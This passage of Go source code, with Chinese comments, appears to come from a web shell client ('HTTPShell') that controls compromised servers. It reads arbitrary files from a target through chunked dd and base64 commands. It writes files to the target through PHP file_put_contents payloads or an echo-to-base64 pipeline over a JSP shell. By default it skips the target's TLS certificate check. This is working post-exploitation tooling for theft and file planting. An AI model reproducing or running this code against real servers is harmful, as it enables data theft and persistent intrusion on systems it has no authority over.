			return nil, opError("read", "读取失败（文件不存在或无权限）: %s", path)
		}
		chunk, err := base64.StdEncoding.DecodeString(strings.TrimSpace(raw))
		if err != nil {
			return nil, opError("read", "回显 base64 解码失败（回显被污染）: %v", err)
		}
		out = append(out, chunk...)
		if len(chunk) < ChunkSize {
			return out, nil // 短块 = EOF
		}
	}
}

// readFileShell 是 JSP 退化读路径：linux 用 dd 分块 + base64。
func (s *HTTPShell) readFileShell(ctx context.Context, path string) ([]byte, error) {
	q := shellQuote(path)
	var out []byte
	for skip := 0; ; skip++ {
		stdout, _, err := s.execSh(ctx,
			fmt.Sprintf("dd if=%s bs=%d skip=%d 2>/dev/null | base64 -w0", q, ChunkSize, skip), 60*time.Second)
		if err != nil {
			return nil, err
		}
		chunk, derr := base64.StdEncoding.DecodeString(strings.TrimSpace(stdout))
		if derr != nil {
			return nil, opError("read", "回显 base64 解码失败: %v（原始摘要: %q)", derr, excerpt(stdout, 200))
		}
		out = append(out, chunk...)
		if len(chunk) < ChunkSize {
			return out, nil
		}
	}
}

// WriteFile 写目标侧文件，按 ChunkSize 分块 append（base64 密文直达目标侧解码）。
func (s *HTTPShell) WriteFile(ctx context.Context, path string, data []byte) error {
	if strings.TrimSpace(path) == "" {
		return opError("write", "path 为空")
	}
	if s.isPHP() {
		return s.writeFilePHP(ctx, path, data)
	}
	return s.writeFileSh(ctx, path, data)
}

func (s *HTTPShell) writeFilePHP(ctx context.Context, path string, data []byte) error {
	if len(data) == 0 {
		data = []byte{} // 显式建空文件
	}
	for off := 0; off < len(data) || (off == 0 && len(data) == 0); off += ChunkSize {
		end := off + ChunkSize
		if end > len(data) {
			end = len(data)
		}
		chunk := data[off:end]
		flag := "0"
		if off > 0 {
			flag = "FILE_APPEND"
		}
		m := newSentinel()
		payload := `echo "` + m.start + `";` +
			`$r=@file_put_contents(base64_decode("` + b64e([]byte(path)) + `"),` +
			`base64_decode("` + b64e(chunk) + `"),` + flag + `);` +
			`echo ($r===false?"WRITEFAIL":"WRITEOK");` +
			`echo "\n` + m.end + `";`
		raw, err := s.phpFileOp(ctx, payload, m, 90*time.Second)
		if err != nil {
			return err
		}
		if strings.Contains(raw, "WRITEFAIL") {
			return opError("write", "写入失败（目录不可写）: %s（第 %d 块）", path, off/ChunkSize+1)
		}
		if !strings.Contains(raw, "WRITEOK") {
			return opError("write", "写入确认异常：目标回显 %q", excerpt(raw, 200))
		}
		if len(data) == 0 || end >= len(data) {
			return nil
		}
	}
	return nil
}

// writeFileSh 是 JSP(linux) 路径：分块 echo b64 | base64 -d >> 目标。
func (s *HTTPShell) writeFileSh(ctx context.Context, path string, data []byte) error {
	q := shellQuote(path)
	for off := 0; off < len(data) || (off == 0 && len(data) == 0); off += ChunkSize {
		end := off + ChunkSize
		if end > len(data) {
			end = len(data)
		}
		op := ">"
		if off > 0 {
			op = ">>"
		}
		_, _, err := s.execSh(ctx, "echo "+b64e(data[off:end])+" | base64 -d "+op+" "+q, 90*time.Second)
		if err != nil {
			return err
		}
		if len(data) == 0 || end >= len(data) {
			return nil
		}
	}
	return nil
}

// shellQuote 是 sh 单引号转义（路径）。
func shellQuote(p string) string {
	return "'" + strings.ReplaceAll(p, "'", `'\''`) + "'"
}

// sessionTLSInsecure 返回是否跳过目标证书校验：默认跳过（自签/IP 证书），
// KAIYANG_SESSION_TLS_VERIFY=1 时强制校验。
func sessionTLSInsecure() bool {
	return os.Getenv("KAIYANG_SESSION_TLS_VERIFY") != "1"
}
